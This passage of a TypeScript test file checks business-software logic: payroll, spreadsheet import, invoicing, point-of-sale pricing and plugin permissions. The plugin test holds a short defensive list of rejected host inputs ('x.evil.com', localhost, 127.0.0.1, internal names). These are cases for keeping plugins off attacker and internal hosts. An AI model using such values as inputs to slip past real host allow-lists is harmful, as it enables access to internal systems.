	assert.equal(lowStockNotice(0, '2026-12-11', '/x', 'Go'), null);
	assert.deepEqual(lowStockNotice(3, '2026-12-11', '/x', 'Go'), { code: 'low_stock', date: '2026-12-11', n: 3, href: '/x', cta: 'Go', key: 'low_stock:2026-12-11', tone: 'warn' });
	assert.equal(expiringNotice(0, '2026-12-11', '/x', 'Go'), null);
	assert.equal(expiringNotice(2, '2026-12-11', '/x', 'Go')?.key, 'expiring_stock:2026-12-11');
});

test('batches: what is left to assign, expiry against the warning window', () => {
	assert.equal(lotsLeft('5', [{ lot: 'A', quantity: '2' }, { lot: 'B', quantity: '1.5' }]), 1.5);
	assert.equal(lotsLeft('-3', [{ lot: 'A', quantity: '3' }]), 0, 'a negative adjustment counts by its size');
	assert.equal(lotsLeft('1', [{ lot: 'S1', quantity: '1' }, { lot: 'S2', quantity: '1' }]), -1, 'too many serials');
	assert.equal(lotsLeft('0.3', [{ quantity: '0.1' }, { quantity: '0.2' }]), 0, 'no floating-point leftovers');
	const s = [{ lot: 'S1', quantity: '1' }, { lot: 'S2', quantity: '1' }, { lot: 'S3', quantity: '1' }];
	assert.deepEqual(trimLots(s, '2'), s.slice(0, 2), 'a credit note for 2 of 3 serials keeps the first two');
	assert.deepEqual(trimLots([{ lot: 'A', quantity: '5' }, { lot: 'B', quantity: '5' }], '7'), [{ lot: 'A', quantity: '5' }, { lot: 'B', quantity: '2' }]);
	assert.deepEqual(trimLots(s, ''), s, 'nothing trimmed while the quantity is empty');
	assert.equal(expiryState(null, '2026-12-12', 30), null);
	assert.equal(expiryState('2026-12-11', '2026-12-12', 30), 'expired');
	assert.equal(expiryState('2026-12-12', '2026-12-12', 30), 'expiring', 'expires today: still sellable today');
	assert.equal(expiryState('2027-01-11', '2026-12-12', 30), 'expiring', 'the last day of the window');
	assert.equal(expiryState('2027-01-12', '2026-12-12', 30), null);
});

test('task due times: quick choices, form fields, severity', () => {
	const at = (y: number, m: number, d: number, h: number, min = 0) => new Date(y, m - 1, d, h, min);
	assert.deepEqual(quickDue(at(2026, 12, 12, 11, 0), { hours: 5 }), { date: '2026-12-12', time: '16:00' }, 'call back in 5 hours at 11:00');
	assert.deepEqual(quickDue(at(2026, 12, 12, 22, 30), { hours: 2 }), { date: '2026-12-13', time: '00:30' });
	assert.deepEqual(quickDue(at(2026, 12, 31, 18, 45), { tomorrow: 9 }), { date: '2027-01-01', time: '09:00' });
	assert.deepEqual(dueFields('2026-12-12', '', '2026-12-10'), { due_date: '2026-12-12', due_at: null }, 'date-only');
	assert.deepEqual(dueFields('', '', '2026-12-10'), { due_date: null, due_at: null });
	assert.deepEqual(dueFields('2026-12-12', '16:00', 'x'), { due_date: '2026-12-12', due_at: at(2026, 12, 12, 16).toISOString() }, 'local time');
	assert.equal(dueFields('', '16:00', '2026-12-10').due_at, at(2026, 12, 10, 16).toISOString(), 'a time alone is today');
	const now = Date.parse('2026-12-12T12:00:00Z');
	const timed = (min: number) => ({ due_date: '2026-12-12', due_at: new Date(now + min * 60_000).toISOString() });
	assert.equal(taskSeverity(timed(30), now, '2026-12-12'), 'info', 'later today');
	assert.equal(taskSeverity(timed(0), now, '2026-12-12'), 'warning', 'due now');
	assert.equal(taskSeverity(timed(-29), now, '2026-12-12'), 'warning');
	assert.equal(taskSeverity(timed(-30), now, '2026-12-12'), 'critical', 'overdue');
	assert.equal(taskSeverity({ due_date: '2026-12-12', due_at: null }, now, '2026-12-12'), 'warning', 'due today');
	assert.equal(taskSeverity({ due_date: '2026-12-11', due_at: null }, now, '2026-12-12'), 'critical');
	assert.deepEqual(becameDue([{ id: 'a', ...timed(-1) }, { id: 'b', ...timed(-5) }, { id: 'c', ...timed(1) }, { id: 'd', due_date: '2026-12-12', due_at: null }], now - 120_000, now).map((x) => x.id), ['a']);
});

test('notification bell: by severity, then the soonest; a count for due tasks, else a dot', () => {
	const now = Date.parse('2026-12-12T12:00:00Z');
	const task = (id: string, due_date: string, min: number | null) => ({ id, due_date, due_at: min === null ? null : new Date(now + min * 60_000).toISOString() });
	const golive: Notice = { code: 'einvoicing_golive', date: '2027-07-01' };
	const items = bellItems(
		[task('later', '2026-12-12', 120), task('today', '2026-12-12', null), task('now', '2026-12-12', -5), task('late', '2026-12-12', -90), task('yesterday', '2026-12-11', null)],
		[golive, lowStockNotice(3, '2026-12-12', '/x', 'Go')!, licenceNotice('2026-12-01', '2026-12-12')!, licenceNotice('2027-01-05', '2026-12-12')!],
		now,
		'2026-12-12'
	);
	assert.deepEqual(
		items.map((i) => `${i.severity}:${'task' in i ? i.task.id : i.notice.code}`),
		[
			'critical:licence_expired', // 1 Dec
			'critical:yesterday', // end of 11 Dec
			'critical:late', // 10:30
			'warning:now', // 11:55
			'warning:today', // any time today: after the timed ones
			'warning:low_stock', // today, after the tasks
			'warning:licence_expiry', // 5 Jan
			'info:later',
			'info:einvoicing_golive'
		]
	);
	assert.deepEqual(bellMark(items), { count: 4, severity: 'critical' }, 'four tasks due or overdue, red');
	assert.deepEqual(bellMark(bellItems([task('later', '2026-12-12', 60)], [golive], now, '2026-12-12')), { count: 0, severity: 'info' }, 'a dot only');
	assert.equal(bellMark([]), null);
});

test('replies read aloud: markdown stripped, long answers cut at a sentence', () => {
	assert.equal(speakable('Created a **draft invoice**:\n- `INV-1` for [Oasis](/c/1)'), 'Created a draft invoice: INV-1 for Oasis');
	const long = 'This sentence is long enough. '.repeat(80);
	const spoken = speakable(long);
	assert.ok(spoken.length <= 1500 && spoken.endsWith('.'), spoken.slice(-20));
	assert.equal(speakable('   '), '');
});

test('time durations: decimal hours, h:mm and minutes', () => {
	assert.equal(parseDuration('1.5'), 90);
	assert.equal(parseDuration('1,25'), 75);
	assert.equal(parseDuration('1:30'), 90);
	assert.equal(parseDuration('45m'), 45);
	assert.equal(parseDuration('2h'), 120);
	assert.equal(parseDuration(''), 0);
	assert.equal(parseDuration('1:75'), null);
	assert.equal(parseDuration('abc'), null);
	assert.equal(formatDuration(90), '1:30');
	assert.equal(formatDuration(5), '0:05');
});

test('payroll: what a line deducts besides its typed deductions', () => {
	const pension = { scheme: 'gpssa_2023', salary: '10000', employee: '1100', employer: '1250', government: '250' };
	const attendance = { timesheets: [], months: [], overtime: '0', deductions: '50.10', unpaid_days: 0, overtime_minutes: 0, half_pay_days: 1, overpaid: '0.20' };
	assert.equal(fixedDeductions({}), '0.00');
	assert.equal(fixedDeductions({ pension, attendance }), '1150.30');
	// A share the pay could not carry, and one given back later.
	assert.equal(fixedDeductions({ pension, pension_carried: '454.84' }), '645.16');
	assert.equal(fixedDeductions({ pension, pension_carried: '-454.84' }), '1554.84');
	// A settlement gives back a share for a month that does not count.
	assert.equal(fixedDeductions({ pension: { ...pension, employee: '-500' } }), '-500.00');
});

test('payroll register: auto-mapping and row mapping', () => {
	const csv = parseCsv(
		'Employee Name,Labour Card No,IBAN,Basic Salary,Housing Allowance,Overtime,Deductions,Net Pay,Date of Joining\n' +
			'Omar Khan,0012345678,ae07 0331 2345 6789 0123 456,"8,000.00",2000,450,-200,10250,15/01/2025\n'
	);
	const map = autoMap(csv.headers, 'payroll');
	assert.equal(map.person_id, 1);
	assert.equal(map.basic, 3);
	const row = mapPayroll(csv.rows[0]!.cells, map, 'DMY');
	assert.equal(row.person_id, '0012345678');
	assert.equal(row.iban, 'AE070331234567890123456');
	assert.equal(row.basic, '8000.00');
	assert.equal(row.deductions, '200.00', 'deductions are positive whatever the sign');
	assert.equal(row.joining_date, '2025-01-15');
	assert.equal(mapPayroll(['45672'], { joining_date: 0 }, 'DMY').joining_date, '2025-01-15', 'Excel day number');
	const days = (cell: string) => mapPayroll([cell], { leave_days: 0 }, 'DMY').leave_days;
	assert.deepEqual([days('1'), days('1.00'), days('٣'), days('0')], [1, 1, 3, 0]);
	assert.deepEqual([days('0.4'), days('0.5'), days('0.004'), days('-1'), days('two')], Array(5).fill('#VALUE!'), 'half a day is neither none nor one');
});

/** A zip with stored (uncompressed) entries, enough to exercise the XLSX reader. */
function storedZip(files: Record<string, string>): ArrayBuffer {
	const enc = new TextEncoder();
	const le = (n: number, bytes: number) => Array.from({ length: bytes }, (_, i) => (n >>> (8 * i)) & 0xff);
	const zeros = (n: number) => new Array<number>(n).fill(0);
	const parts: number[] = [];
	const central: number[] = [];
	let count = 0;
	for (const [name, text] of Object.entries(files)) {
		const [nb, data] = [Array.from(enc.encode(name)), Array.from(enc.encode(text))];
		const sizes = [...le(0, 4), ...le(data.length, 4), ...le(data.length, 4), ...le(nb.length, 2)];
		central.push(...le(0x02014b50, 4), ...le(20, 2), ...le(20, 2), ...zeros(8), ...sizes, ...zeros(12), ...le(parts.length, 4), ...nb);
		parts.push(...le(0x04034b50, 4), ...le(20, 2), ...zeros(8), ...sizes, 0, 0, ...nb, ...data);
		count++;
	}
	const eocd = [...le(0x06054b50, 4), ...zeros(4), ...le(count, 2), ...le(count, 2), ...le(central.length, 4), ...le(parts.length, 4), 0, 0];
	return new Uint8Array([...parts, ...central, ...eocd]).buffer;
}

test('XLSX: first worksheet with shared, inline and number cells', async () => {
	const zip = storedZip({
		'xl/sharedStrings.xml': '<sst><si><t>Name</t></si><si><r><t>Basic </t></r><r><t>Salary</t></r></si><si><t>Ali &amp; Co</t></si></sst>',
		'xl/worksheets/sheet1.xml':
			'<worksheet><sheetData><row r="1"><c r="A1" t="s"><v>0</v></c><c r="B1" t="s"><v>1</v></c></row>' +
			'<row r="2"><c r="A2" t="s"><v>2</v></c><c r="C2"><v>8000</v></c></row>' +
			'<row r="3"><c r="A3" t="inlineStr"><is><t>Sara</t></is></c><c r="B3"><v>4000.5</v></c></row></sheetData></worksheet>'
	});
	const sheet = await readXlsx(zip);
	assert.deepEqual(sheet.headers, ['Name', 'Basic Salary']);
	assert.deepEqual(
		sheet.rows.map((r) => r.cells),
		[
			['Ali & Co', '', '8000'],
			['Sara', '4000.5']
		]
	);
	assert.equal(sheet.rows[1]!.line, 3);
	// The text a formula made is text like any other: 15.000 is asked about where a point groups thousands, a number never.
	const cells = '<c r="A2" t="str"><f>TEXT(A9,"#.##0")</f><v>15.000</v></c><c r="B2" t="inlineStr"><is><t>15.000</t></is></c><c r="C2"><v>10.125</v></c><c r="D2" t="n"><v>10.125</v></c>';
	const amounts = storedZip({ 'xl/worksheets/sheet1.xml': `<worksheet><sheetData><row r="1"><c r="A1" t="inlineStr"><is><t>Open</t></is></c></row><row r="2">${cells}</row></sheetData></worksheet>` });
	try {
		i18n.locale = 'es';
		const [row] = (await readXlsx(amounts)).rows;
		assert.deepEqual(row!.cells.map(normDecimal), [null, null, '10.13', '10.13']);
		assert.equal(mapOpening(row!.cells, { open: 0 }, 'DMY').open, '#VALUE!', 'refused, not 15.00');
	} finally {
		i18n.locale = 'en';
	}
	await assert.rejects(readXlsx(new TextEncoder().encode('not a zip').buffer as ArrayBuffer));
	// A sheet moved to the front in Excel keeps its file: the workbook's order counts, and a hidden sheet is not the first.
	const one = (name: string) => `<worksheet><sheetData><row r="1"><c r="A1" t="inlineStr"><is><t>${name}</t></is></c></row></sheetData></worksheet>`;
	const rel = (id: number, target: string) => `<Relationship Id="rId${id}" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="${target}"/>`;
	const moved = storedZip({
		'xl/workbook.xml': '<workbook><sheets><sheet name="H" sheetId="3" state="hidden" r:id="rId3"/><sheet name="Now" sheetId="2" r:id="rId2"/><sheet name="Old" sheetId="1" r:id="rId1"/></sheets></workbook>',
		'xl/_rels/workbook.xml.rels': `<Relationships>${rel(1, 'worksheets/sheet1.xml')}${rel(2, '/xl/worksheets/sheet2.xml')}${rel(3, 'worksheets/sheet3.xml')}</Relationships>`,
		'xl/worksheets/sheet1.xml': one('Old'),
		'xl/worksheets/sheet2.xml': one('Now'),
		'xl/worksheets/sheet3.xml': one('Hidden')
	});
	assert.deepEqual((await readXlsx(moved)).headers, ['Now']);
});

import { neighbour, totals, type Deal, type Stage } from './crm.ts';

test('crm board: keyboard moves stop at the ends, totals stay per currency', () => {
	const stages: Stage[] = ['lead', 'won', 'lost'].map((id) => ({ id, name: id, probability: 0, kind: 'open' }));
	assert.equal(neighbour(stages, 'lead', 1)?.id, 'won');
	assert.equal(neighbour(stages, 'lead', -1), null);
	assert.equal(neighbour(stages, 'lost', 1), null);
	assert.equal(neighbour(stages, 'gone', 1), null);
	const deal = (value: string, currency: string) => ({ value, currency, weighted_value: '0' }) as Deal;
	assert.deepEqual(totals([deal('0.10', 'AED'), deal('0.20', 'AED'), deal('5', 'USD')], 'value'), [
		{ currency: 'AED', amount: '0.30' },
		{ currency: 'USD', amount: '5.00' }
	]);
});

import { Downsampler, decodeUlaw, encodeUlaw, pcmToUlaw, ulawToPcm } from './calls.ts';

test('calls: µ-law matches G.711 and the microphone is brought down to 8 kHz', () => {
	assert.equal(pcmToUlaw(0), 0xff);
	assert.equal(ulawToPcm(0xff), 0);
	assert.equal(ulawToPcm(0x00), -32124);
	assert.equal(ulawToPcm(0x80), 32124);
	for (const s of [-32000, -1000, -100, 100, 1000, 8000, 32000]) {
		assert.ok(Math.abs(ulawToPcm(pcmToUlaw(s)) - s) <= Math.abs(s) / 16 + 8, String(s));
	}
	const back = decodeUlaw(encodeUlaw([0.5, -0.5, 0]));
	assert.ok(Math.abs(back[0] - 0.5) < 0.02 && Math.abs(back[1] + 0.5) < 0.02 && back[2] === 0);
	// 48 kHz → 8 kHz averages groups of 6; 44.1 kHz keeps the fractional position between chunks.
	assert.deepEqual(new Downsampler(6).push([1, 1, 1, 1, 1, 1, 0, 0, 0, 0, 0, 0]), [1, 0]);
	const d = new Downsampler(44100 / 8000);
	const zeros = new Array(22050).fill(0);
	const n = d.push(zeros).length + d.push(zeros).length;
	assert.ok(Math.abs(n - 8000) <= 1, String(n)); // one sample of floating-point slack
});

test('chart ticks are signed and always include zero', () => {
	assert.deepEqual(niceTicks(0, 10_000), [0, 2500, 5000, 7500, 10_000]);
	assert.deepEqual(niceTicks(-5000, 0), [-6000, -4000, -2000, 0]); // a month of credit notes only
	assert.deepEqual(niceTicks(-1000, 3000), [-1000, 0, 1000, 2000, 3000]);
	assert.deepEqual(niceTicks(0, 0), [0]);
});

test('plugin consent: sites as own boxes, groups in catalogue order, required and combos', () => {
	const perm = (id: string, group: string, required = false): Perm => ({ id, group, risk: 'medium', critical: false, required });
	const list = consentList({
		permissions: [perm('secrets.store', 'secrets', true), perm('payroll.read', 'payroll'), perm('net:api.example.com', 'internet', true), perm('customers.read', 'customers')],
		hosts: ['api.example.com', 'cdn.example.com']
	});
	assert.deepEqual(list.map((p) => p.id), ['secrets.store', 'payroll.read', 'net:api.example.com', 'customers.read', 'net:cdn.example.com']);
	assert.equal(list[4].risk, 'high'); // an unasked site is still high-risk internet access
	assert.deepEqual(groupPerms(list).map((g) => g.group), ['customers', 'payroll', 'internet', 'secrets']);
	assert.deepEqual(groupPerms(list)[2].items.map((p) => p.id), ['net:api.example.com', 'net:cdn.example.com']);
	assert.deepEqual(groupPerms([perm('x', 'mystery'), perm('y', 'sales')]).map((g) => g.group), ['sales', 'mystery']);
	assert.deepEqual(missingRequired(list, ['secrets.store']), ['net:api.example.com']);
	assert.deepEqual(missingRequired(list, ['secrets.store', 'net:api.example.com']), []);
	const combo = { code: 'payroll_internet', permissions: ['payroll.read', 'net:api.example.com'] };
	assert.equal(comboLive(combo, ['payroll.read']), false);
	assert.equal(comboLive(combo, ['net:api.example.com', 'payroll.read']), true);
	// Fresh install: nothing ticked; update: what is granted and still asked stays ticked, new ones off.
	assert.deepEqual(initialGrant({ installed: null }, list), []);
	assert.deepEqual(initialGrant({ installed: { id: 'i', version: '1', granted: ['payroll.read', 'files.read'] } }, list), ['payroll.read']);
	assert.deepEqual(describe('net:x.com', []), { id: 'net:x.com', group: 'internet', risk: 'high', critical: false });
	assert.equal(describe('tax.file', [{ id: 'tax.file', group: 'tax', risk: 'critical', critical: true }]).critical, true);
	assert.equal(loc({ en: 'Pay', ar: 'ادفع' }, 'ar'), 'ادفع');
	assert.equal(loc({ en: 'Pay' }, 'ar'), 'Pay');
	assert.equal(loc('Plain', 'en'), 'Plain');
	assert.deepEqual([widgetKind(42), widgetKind({ value: 1, caption: 'x' }), widgetKind(['a']), widgetKind({ columns: ['a'], rows: [] })], ['number', 'number', 'list', 'table']);
	// A host template is granted as the one site typed for it (one DNS label), pasted URLs included.
	const shop = 'net:*.myshopify.com';
	assert.equal(labelOf(' https://My-Store.myshopify.com/admin ', 'myshopify.com'), 'my-store');
	assert.deepEqual(concreteGrant(['ui.extend', shop], { [shop]: 'my-store' }), ['ui.extend', 'net:my-store.myshopify.com']);
	for (const bad of ['', 'a.b', '-x', 'my_store', 'x.evil.com']) assert.equal(concreteGrant([shop], { [shop]: bad }), null, bad);
	assert.deepEqual(concreteGrant(['ui.extend'], {}), ['ui.extend'], 'unticked: nothing to name');
	const installed = { id: 'i', version: '1', granted: ['ui.extend', 'net:my-store.myshopify.com'] };
	assert.equal(namedLabel(shop, installed.granted), 'my-store');
	assert.deepEqual(initialGrant({ installed }, [perm(shop, 'internet', true)]), [shop], 'an update keeps the named site ticked');
	// The site template `net:*` (a WooCommerce store): the one exact public host typed, pasted URLs included.
	const site = 'net:*';
	assert.deepEqual(concreteGrant(['ui.extend', site], { [site]: ' https://Shop.Example.com/wp-admin ' }), ['ui.extend', 'net:shop.example.com']);
	for (const bad of ['', 'shop', '127.0.0.1', '[::1]', 'localhost', 'shop.local', 'db.internal', 'shop.example.com:8443', 'a..b', '*.example.com'])
		assert.equal(concreteGrant([site], { [site]: bad }), null, bad);
	assert.equal(namedLabel(site, ['ui.extend', 'net:shop.example.com']), 'shop.example.com');
	assert.equal(namedLabel(site, ['ui.extend']), '');
});

test('plugin strings: every catalogue permission of docs/PLUGINS.md, group and risk has a description', () => {
	const doc = readFileSync(new URL('../../../docs/PLUGINS.md', import.meta.url), 'utf8');
	const ids = [...doc.matchAll(/^\| `([a-z]+\.[a-z]+)` \|/gm)].map((m) => m[1]);
	assert.ok(ids.length >= 30, `catalogue rows found: ${ids.length}`);
	const keys: Record<string, string> = en;
	for (const id of ids) assert.ok(keys[`plg.perm.${id}`], `plg.perm.${id}`);
	for (const g of [...GROUPS, 'other']) assert.ok(keys[`plg.group.${g}`], `plg.group.${g}`);
	for (const r of ['low', 'medium', 'high', 'critical']) assert.ok(keys[`plg.risk.${r}`], `plg.risk.${r}`);
});

// Official VAT 201 and Corporate Tax labels, tax categories and printed-document labels stay in English.
const KEEP_ENGLISH = ['box.', 'ct.', 'tax.', 'p.', 'ex.box.', 'ex.decl.'];
const holes = (s: string) => (s.match(/\{[a-z_]+\}/g) ?? []).sort().join();

test('panel translations: real keys, the same placeholders, official labels left in English', () => {
	const source: Record<string, string> = en;
	for (const [name, dict] of Object.entries({ ru, zh, hi, es })) {
		for (const [k, v] of Object.entries(dict)) {
			assert.ok(k in source, `${name}: unknown key ${k}`);
			assert.ok(!KEEP_ENGLISH.some((p) => k.startsWith(p)), `${name}: ${k} must stay in English`);
			assert.equal(holes(v), holes(source[k]), `${name}: placeholders of ${k}`);
			assert.ok(v.trim(), `${name}: ${k} is empty`);
		}
	}
});

import { readdirSync } from 'node:fs';
import { en as coreEn } from './i18n/en.ts';
import { ar as coreAr } from './i18n/ar.ts';

// dicts.ts spreads the modules over the core: a module key equal to a core key (or another module's) silently
// replaces that label everywhere.
test('i18n modules: no key redefines a core key or another module\'s', async () => {
	const owner = new Map([...Object.keys(coreEn), ...Object.keys(coreAr)].map((k) => [k, 'core']));
	const clashes: string[] = [];
	for (const file of readdirSync(new URL('../../src/lib/i18n/modules/', import.meta.url)).sort()) {
		const name = file.replace(/\.ts$/, '');
		const m: { en?: object; ar?: object } = await import(`./i18n/modules/${name}.ts`);
		for (const k of new Set([...Object.keys(m.en ?? {}), ...Object.keys(m.ar ?? {})])) {
			const first = owner.get(k);
			if (first) clashes.push(`${name}: ${k} (also in ${first})`);
			else owner.set(k, name);
		}
	}
	assert.ok(owner.size > Object.keys(coreEn).length, 'modules found');
	assert.deepEqual(clashes, []);
});

import { balances, statement as portalStatement, type Entry } from './portal.ts';

test('portal balances keep overpayments as credit until refunded', () => {
	const entry = (kind: Entry['kind'], amount: string, currency = 'AED'): Entry => ({ date: '2026-03-01', kind, number: 'X', currency, amount });
	const entries = [entry('invoice', '500'), entry('payment', '-600'), entry('invoice', '50'), entry('invoice', '25', 'USD')];
	assert.deepEqual(balances(entries), [{ currency: 'AED', amount: '-50.00' }, { currency: 'USD', amount: '25.00' }]);
	assert.equal(balances([...entries, entry('refund', '100')])[0].amount, '50.00');
});

test('portal statement: opening before the period, running balance, closing, per currency', () => {
	const e = (date: string, kind: Entry['kind'], amount: string, currency = 'AED'): Entry => ({ date, kind, number: 'X', currency, amount });
	const entries = [
		e('2026-01-05', 'invoice', '1050.00'),
		e('2026-01-20', 'payment', '-300.00'),
		e('2026-02-01', 'credit_note', '-210.00'),
		e('2026-02-03', 'invoice', '100.10'),
		e('2026-03-01', 'refund', '50.00'),
		e('2026-02-10', 'invoice', '10.00', 'USD')
	];
	const [aed, usd] = portalStatement(entries, '2026-02-01', '2026-02-28');
	assert.equal(aed.currency, 'AED');
	assert.equal(aed.opening, '750.00', 'everything before the period');
	assert.deepEqual(aed.lines.map((l) => l.balance), ['540.00', '640.10']);
	assert.equal(aed.closing, '640.10', 'lines after the period are left out');
	assert.equal(usd.opening, '0.00');
	assert.equal(usd.closing, '10.00');
	assert.equal(portalStatement(entries, '2026-01-01', '2026-12-31')[0].closing, '690.10', 'the whole history adds up');
});

import { fromScan } from './claims.ts';

test('expense claim: a scanned receipt becomes the total paid and a guessed tax document', () => {
	const r = fromScan({ supplier_name: 'Carrefour', supplier_trn: '100111222333003', net_amount: '100.00', vat_amount: '5.00', description: 'Printer paper', category: 'office' });
	assert.deepEqual(r, { supplier_name: 'Carrefour', supplier_trn: '100111222333003', category: 'office', amount: '105.00', vat_amount: '5.00', notes: 'Printer paper', vat_document: 'simplified' });
	assert.equal(fromScan({ net_amount: '42.50', vat_amount: '0.00' }).vat_document, 'none', 'no VAT, no tax invoice');
	assert.equal(fromScan({ supplier_name: 'Taxi', net_amount: '50' }).amount, '50.00');
	assert.equal(fromScan({}).amount, undefined);
	const abroad = fromScan({ supplier_name: 'SaaS Inc', net_amount: '100.00', vat_amount: '5.00', currency: 'USD', treatment: 'reverse_charge' });
	assert.equal(abroad.treatment, 'reverse_charge');
	assert.equal(fromScan({ treatment: 'import_goods', net_amount: '100' }).treatment, 'import_goods');
	assert.deepEqual([abroad.amount, abroad.vat_amount, abroad.vat_document], ['100.00', '0.00', 'none'], 'self-assessed VAT is not what was paid');
});

import * as sales from './sales.ts';

test('commercial titles agree across receipts, refunds and advances', () => {
	const sale = { kind: 'invoice', b2c: true, type_code: '480', lines: [{ tax_category: 'O' }] };
	const title = (extra: object, registered = false) => sales.documentTitle({ ...sale, ...extra } as never, registered);
	assert.equal(title({}), 'p.invoice_out_of_scope');
	assert.equal(title({ kind: 'credit_note', type_code: '81' }), 'p.credit_note_out_of_scope');
	assert.equal(title({ deposit: true }), 'p.deposit_out_of_scope');
	assert.equal(title({ type_code: null }), 'p.invoice_out_of_scope');
	assert.equal(title({ type_code: null }, true), 'p.invoice_out_of_scope');
	assert.equal(title({ type_code: null, lines: [{ tax_category: 'Z' }] }, true), 'p.simplified_tax_invoice');
	assert.equal(title({ type_code: '380', deposit: true }, true), 'p.deposit_simplified');
	assert.equal(title({ type_code: '381', kind: 'credit_note' }, true), 'p.credit_note');
});

test('point of sale: compounded discounts, shelf prices and the cart as the invoice computes them', () => {
	assert.equal(compound('10', '5'), '14.50'); // 100 − 90 × 95 / 100
	assert.equal(compound('12.5', '7.5'), '19.06'); // 19.0625 → 19.06
	assert.equal(compound('', ''), '');
	assert.equal(compound('', '100'), '100.00');
	assert.equal(compound('1.234', ''), '', 'at most 2 decimals');
	const item = (id: string, price: string, tax_category: 'S' | 'Z', extra: Partial<PosItem> = {}): PosItem => ({
		id, name: id, item_type: 'G', unit_code: 'H87', price, currency: 'AED', tax_category, on_hand: null, ...extra
	});
	const beans = item('beans', '40', 'S', { barcode: '6291234567890', sku: 'BN-1' });
	const water = item('water', '9.5238', 'S');
	assert.equal(shelfPrice(beans), '42.00');
	assert.equal(shelfPrice(water), '10.00'); // 9.52 + 0.48: the 10.00 shelf price survives the engine's rounding
	const t = cartTotals([{ item: beans, quantity: '2', discount: '5' }, { item: item('pack', '10', 'Z'), quantity: '1', discount: '' }], '');
	assert.deepEqual([t.tax_exclusive, t.tax_total, t.tax_inclusive], ['86.00', '3.80', '89.80']);
	assert.equal(lineGross(t, 0), '79.80');
	assert.equal(byCode([water, beans], '6291234567890')?.id, 'beans');
	assert.equal(byCode([water, beans], 'bn-1')?.id, 'beans', 'SKU, any case');
	assert.equal(byCode([water, beans], 'nope'), undefined);
});

test('point of sale: the till prices by quantity and day as the server does, and takes what the server takes', () => {
	const trade = { currency: 'AED', valid_from: '2026-12-01', valid_to: '2026-12-31', prices: [{ min_quantity: '0', price: '95' }, { min_quantity: '10', price: '90' }, { min_quantity: '50', price: '85' }] };
	const oil: PosItem = { id: 'oil', name: 'Oil', item_type: 'G', unit_code: 'H87', price: '95', catalogue_price: '100', currency: 'AED', tax_category: 'S', on_hand: '3', list: trade };
	const at = (quantity: string, day = '2026-12-28') => priceOf(oil, quantity, day).price;
	assert.deepEqual([at('1'), at('9.9999'), at('10'), at('49.9999'), at('50.0')], ['95', '95', '90', '90', '85']);
	assert.deepEqual([at('10', '2026-11-30'), at('10', '2026-12-01'), at('10', '2026-12-31'), at('10', '2027-01-01')], ['100', '90', '90', '100'], 'on the days of the list only');
	assert.equal(priceOf({ ...oil, list: { ...trade, prices: trade.prices.slice(1) } }, '9', '2026-12-28').price, '100', 'below the first break: the catalogue');
	assert.equal(priceOf({ ...oil, list: undefined, catalogue_price: undefined }).price, '95', 'a copy kept before lists came with it');
	// Ten at 90: 900 and 45 of VAT; nine at 100: 900 and 45 too; eleven at 90: 990 and 49.50.
	const always = { ...oil, list: { currency: 'AED', prices: [{ min_quantity: '10', price: '90' }] } };
	const sold = (quantity: string) => cartTotals([{ item: always, quantity, discount: '' }], '').tax_inclusive;
	assert.deepEqual([sold('9'), sold('10'), sold('11')], ['945.00', '945.00', '1039.50']);
	assert.deepEqual([shelfPrice(always), shelfPrice(always, AED, '10')], ['105.00', '94.50']);
	assert.equal(toLine({ item: always, quantity: '10', discount: '' }, '', { code: 'USD', rate: '3.6725' }).unit_price, '24.5065', '90 / 3.6725');
	assert.deepEqual(['1', '1.2345', '0.0001', '1000000000'].map(quantityOk), [true, true, true, true]);
	assert.deepEqual(['1.23456', '0', '-1', '', '1,5', '1000000000.1'].map(quantityOk), Array(6).fill(false), 'a receipt for it could never be sent');
	const held = queuedUnits([{ lines: [{ item_id: 'oil', quantity: '1' }, { item_id: 'tea', quantity: '0.5' }] }, { lines: [{ item_id: 'oil', quantity: '2' }] }]);
	assert.deepEqual([...held], [['oil', 3], ['tea', 0.5]]);
	const rate = (date: string) => rateIsFresh({ code: 'EUR', rate: '4', date }, '2026-12-28');
	assert.deepEqual(['2026-12-28', '2026-12-27', '2026-12-26', '2026-12-29'].map(rate), [true, true, false, false]);
});

test('point of sale: a quantity break in another currency has no price, and a sale takes the rates as they are now', () => {
	// 100 in AED; from ten on, the register's list has USD 20: nothing an AED sale could charge.
	const item: PosItem = { id: 'oil', name: 'Oil', item_type: 'G', unit_code: 'H87', price: '100', catalogue_price: '100', currency: 'AED', tax_category: 'S', on_hand: null,
		list: { currency: 'USD', prices: [{ min_quantity: '10', price: '20' }] } };
	const usd = { code: 'USD', rate: '3.6725' };
	const line = (quantity: string) => ({ item, quantity, discount: '' });
	assert.deepEqual([hasPrice(line('9')), hasPrice(line('10')), hasPrice(line('10'), usd)], [true, false, true]);
	assert.equal(hasPrice({ ...line('1'), item: { ...item, catalogue_price: '0' } }), true, 'free is a price');
	// AED 400 at 4 is EUR 100; at the 5 published since, EUR 80 and 4 of VAT.
	const net = [{ item: { ...item, catalogue_price: '400' }, quantity: '1', discount: '' }];
	const at = (rate: string) => cartTotals(net, '', saleCurrency([{ code: 'USD', rate: '3.6725', date: '2026-12-28' }, { code: 'EUR', rate, date: '2026-12-28' }], 'EUR'));
	assert.deepEqual([at('4').tax_exclusive, at('5').tax_exclusive, at('5').tax_total, at('5').tax_total_aed], ['100.00', '80.00', '4.00', '20.00']);
	assert.deepEqual([saleCurrency([], 'EUR'), saleCurrency([], 'AED')], [AED, AED]);
});

test('point of sale: a tag or cash the server would refuse is refused before the receipt', () => {
	const item = (id: string, extra: Partial<PosItem> = {}): PosItem => ({ id, name: id, item_type: 'G', unit_code: 'H87', price: '1', currency: 'AED', tax_category: 'S', on_hand: null, ...extra });
	const items = [item('bag'), item('out', { tourist_refund_excluded: true })];
	const sell = (id: string, price: string): Line => ({ description: id, item_id: id, item_type: 'G', quantity: '1', unit_code: 'H87', unit_price: price, tax_category: 'S' });
	const ask = (lines: Line[], more: Partial<Parameters<typeof saleRefused>[1]> = {}, pos: Parameters<typeof saleRefused>[0] = { tourist_refunds: true, cash_limit: '55000' }) =>
		saleRefused(pos, { lines, items, currency: AED, tag: '', cash: '0.00', named: false, ...more });
	assert.equal(ask([sell('bag', '249.99')], { tag: 'T1' }), 'below_minimum');
	assert.equal(ask([sell('bag', '250')], { tag: 'T1' }), null);
	assert.equal(ask([sell('bag', '200'), sell('out', '500')], { tag: 'T1' }), 'below_minimum', 'items outside the scheme do not count');
	assert.equal(ask([sell('bag', '68.08')], { tag: 'T1', currency: { code: 'USD', rate: '3.6725' } }), null, '68.08 × 3.6725 = 250.02');
